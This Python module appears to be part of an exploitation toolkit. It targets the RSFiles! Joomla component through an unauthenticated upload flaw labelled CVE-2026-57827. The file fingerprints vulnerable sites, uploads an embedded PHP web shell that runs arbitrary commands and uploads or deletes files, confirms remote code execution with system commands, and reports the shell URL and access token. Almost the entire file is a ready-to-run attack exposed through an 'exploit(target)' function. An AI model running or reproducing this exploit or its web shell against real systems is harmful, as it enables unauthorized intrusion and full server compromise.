# function/cve_2026_57827.py
"""
CVE-2026-57827 — RSFiles! Joomla Component Unauthenticated File Upload RCE
CVSS 9.8 | Pre-Auth | Split-controller upload bypass

Vulnerability:
    com_rsfiles splits upload into two tasks:
      rsfiles.checkupload  -> permission + extension gate
      rsfiles.upload       -> writes file (NO auth, NO CSRF, NO type check)
    Calling task=rsfiles.upload directly skips the gate.

Affected: RSFiles! < 1.17.12
Fixed:    1.17.12

Contract: exploit(target, **kwargs) -> dict
"""

import re
import os
import time
import random
import hashlib
from dataclasses import dataclass
from typing import Optional

try:
    import requests
    _HAS_REQUESTS = True
except ImportError:
    _HAS_REQUESTS = False

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


VULN_ID         = "CVE-2026-57827"
VULN_NAME       = "RSFiles! Joomla Unauthenticated File Upload RCE"
DEFAULT_TIMEOUT = 10

FILE_FIELD           = "file"
UPLOAD_ENDPOINT      = "/index.php?option=com_rsfiles&task=rsfiles.upload"
CHECKUPLOAD_ENDPOINT = "/index.php?option=com_rsfiles&task=rsfiles.checkupload"
CONTROLLER_PATH      = "/components/com_rsfiles/controllers/rsfiles.php"

DOWNLOAD_PATHS = (
    "/downloads/",
    "/briefcase/",
    "/components/com_rsfiles/downloads/",
    "/images/rsfiles/",
)

DETECT_PATHS = (
    "/components/com_rsfiles/rsfiles.php",
    "/administrator/components/com_rsfiles/rsfiles.xml",
    "/components/com_rsfiles/rsfiles.xml",
    "/media/com_rsfiles/css/rsfiles.css",
)

USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7) AppleWebKit/605.1.15 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36",
)


def _rid(n=8):
    return hashlib.sha256(os.urandom(16)).hexdigest()[:n]


def _rua():
    return random.choice(USER_AGENTS)


def _shell_php(token):
    return (
        '<?php error_reporting(0);$t="' + token + '";'
        'if(!isset($_GET["t"])||$_GET["t"]!==$t){http_response_code(404);die;}'
        '$d=__DIR__;'
        'if(isset($_FILES["f"])){$n=$_POST["n"]?:$_FILES["f"]["name"];'
        'move_uploaded_file($_FILES["f"]["tmp_name"],"$d/$n");die("OK|$n");}'
        'if(isset($_GET["c"])){$x=$_GET["c"]." 2>&1";echo"C|";'
        'if(function_exists("system"))system($x);'
        'elseif(function_exists("passthru"))passthru($x);'
        'elseif(function_exists("exec")){exec($x,$o);echo join("\n",$o);}'
        'elseif(function_exists("shell_exec"))echo shell_exec($x);'
        'else echo"no";echo"|E";die;}'
        'if(isset($_GET["del"])){unlink("$d/".basename($_GET["del"]));die("DEL");}'
        '$fl="";foreach(scandir($d) as $f)if($f!="."&&$f!="..")'
        '$fl.=htmlspecialchars($f)." (".filesize("$d/$f")."b) <a href=\'?t=$t&del=$f\'>[del]</a><br>";'
        'echo"<html><body style=\'font-family:monospace;background:#111;color:#0f0;padding:20px\'>'
        '<h2>think</h2><p>Dir: $d</p><form method=post enctype=multipart/form-data>'
        '<input type=file name=f><button>Upload</button></form>'
        '<form method=get><input name=t value=$t type=hidden>'
        '<input name=c placeholder=cmd><button>Exec</button></form>'
        '<hr>$fl</body></html>";'
    ).encode()


@dataclass
class _Result:
    host: str
    status: str = "pending"
    detected: bool = False
    version: Optional[str] = None
    upload_ok: bool = False
    shell_url: Optional[str] = None
    token: Optional[str] = None
    rce: bool = False
    output: Optional[str] = None
    error: Optional[str] = None
    elapsed: float = 0.0


class _Engine:
    def __init__(self, debug=False, cleanup=True, timeout=DEFAULT_TIMEOUT):
        self.debug = debug
        self.cleanup = cleanup
        self.timeout = timeout

    def _log(self, host, msg):
        if self.debug:
            print("  [%s] %s" % (host, msg))

    def _sess(self):
        if not _HAS_REQUESTS:
            raise RuntimeError("requests library not installed")
        s = requests.Session()
        s.headers.update({"User-Agent": _rua()})
        s.verify = False
        return s

    def detect(self, host):
        sess = self._sess()
        for proto in ("https://", "http://"):
            base = proto + host
            for path in DETECT_PATHS:
                try:
                    r = sess.get(base + path, timeout=self.timeout)
                    if r.status_code != 200:
                        continue
                    if path.endswith(".xml"):
                        m = re.search(r"<version>([0-9.]+)</version>", r.text)
                        if m:
                            return True, m.group(1)
                    if "rsfiles" in r.text.lower():
                        for vpath in (
                            "/administrator/components/com_rsfiles/rsfiles.xml",
                            "/components/com_rsfiles/rsfiles.xml",
                        ):
                            try:
                                vr = sess.get(base + vpath, timeout=self.timeout)
                                if vr.status_code == 200:
                                    m = re.search(r"<version>([0-9.]+)</version>", vr.text)
                                    if m:
                                        return True, m.group(1)
                            except Exception:
                                pass
                        return True, None
                except Exception:
                    pass
            try:
                r = sess.get(base + CONTROLLER_PATH, timeout=self.timeout)
                if r.status_code == 200 and "rsfiles" in r.text.lower():
                    return True, None
            except Exception:
                pass
            break
        return False, None

    def deploy(self, host):
        pid = _rid(8)
        token = _rid(16)
        content = _shell_php(token)
        for shell_name in (".%s.php" % pid, "%s.php" % pid):
            sess = self._sess()
            for proto in ("https://", "http://"):
                base = proto + host
                url = base + UPLOAD_ENDPOINT
                files = {FILE_FIELD: (shell_name, content, "application/octet-stream")}
                data = {
                    "option": "com_rsfiles",
                    "task": "rsfiles.upload",
                    "folder": "",
                    "from": "",
                    "overwrite": "1",
                }
                try:
                    r = sess.post(url, files=files, data=data,
                                  timeout=self.timeout, allow_redirects=False)
                except Exception:
                    continue
                if r.status_code not in (200, 302, 500):
                    continue
                for dl_path in DOWNLOAD_PATHS:
                    shell_url = base + dl_path + shell_name
                    try:
                        sr = sess.get("%s?t=%s" % (shell_url, token), timeout=5)
                        if sr.status_code == 200 and "think</h2>" in sr.text and "<?php" not in sr.text:
                            return {"url": shell_url, "token": token, "name": shell_name}
                    except Exception:
                        pass
                if r.text:
                    m = re.search(
                        r'(?:path|url|file|location)["\']?\s*[:=]\s*["\']?([^"\'\s<>]+)',
                        r.text, re.IGNORECASE,
                    )
                    if m:
                        ex = m.group(1)
                        shell_url = ex if ex.startswith("http") else (base + "/" + ex.lstrip("/"))
                        if not shell_url.endswith(shell_name):
                            shell_url = shell_url.rstrip("/") + "/" + shell_name
                        try:
                            sr = sess.get("%s?t=%s" % (shell_url, token), timeout=5)
                            if sr.status_code == 200 and "think</h2>" in sr.text:
                                return {"url": shell_url, "token": token, "name": shell_name}
                        except Exception:
                            pass
                break
        return None

    def run(self, host):
        t0 = time.time()
        host = host.strip().rstrip("/")
        host = re.sub(r"^https?://", "", host)
        if not re.match(r"^[\w.-]+:\d+$", host):
            host = host.split(":")[0]
        r = _Result(host=host)

        detected, version = self.detect(host)
        if not detected:
            r.status = "not_found"
            r.elapsed = time.time() - t0
            return r
        r.detected = True
        r.version = version

        shell = self.deploy(host)
        if shell:
            r.shell_url = shell["url"]
            r.upload_ok = True
            r.token = shell["token"]
            sess = self._sess()
            try:
                resp = sess.get(
                    "%s?t=%s&c=id;hostname;uname+-a" % (shell["url"], r.token),
                    timeout=self.timeout,
                )
                m = re.search(r"C\|(.*?)\|E", resp.text, re.DOTALL)
                if m and m.group(1).strip():
                    r.rce = True
                    r.output = m.group(1).strip()[:300]
            except Exception:
                pass
            if self.cleanup and r.upload_ok:
                try:
                    sess.get("%s?t=%s&del=%s" % (shell["url"], r.token, shell["name"]), timeout=5)
                except Exception:
                    pass
            r.status = "rce" if r.rce else "uploaded"
        else:
            r.status = "failed"
        r.elapsed = time.time() - t0
        return r


def exploit(target, debug=False, cleanup=True, timeout=DEFAULT_TIMEOUT, **kwargs):
    if not _HAS_REQUESTS:
        return {
            "success": False, "rce": False,
            "target": target, "vuln": VULN_ID,
            "output": "", "details": {"shell_url": None, "uploaded": False},
            "error": "requests library not installed (pip install requests)",
        }

    try:
        r = _Engine(debug=debug, cleanup=cleanup, timeout=timeout).run(target)
    except Exception as e:
        return {
            "success": False, "rce": False,
            "target": target, "vuln": VULN_ID,
            "output": "", "details": {"shell_url": None, "uploaded": False},
            "error": "unexpected exception: %s" % e,
        }

    # shell_url is set ONLY if the shell was fetched back successfully
    shell_url = r.shell_url if r.upload_ok else None
    success = bool(r.rce or r.upload_ok)

    if r.rce:
        summary = "RCE confirmed: %s" % (r.output or shell_url)
    elif r.upload_ok:
        summary = "shell written at %s (exec not confirmed)" % shell_url
    elif r.detected:
        summary = "RSFiles! detected%s but upload failed" % (
            " v" + r.version if r.version else "",
        )
    else:
        summary = "RSFiles! not detected"

    return {
        "success": success,
        "rce": bool(r.rce),
        "target": r.host,
        "vuln": VULN_ID,
        "output": summary,
        "details": {
            "status": r.status,
            "detected": r.detected,
            "version": r.version,
            "uploaded": r.upload_ok,
            "shell_url": shell_url,
            "token": r.token,
            "elapsed": round(r.elapsed, 2),
        },
        "error": r.error,
    }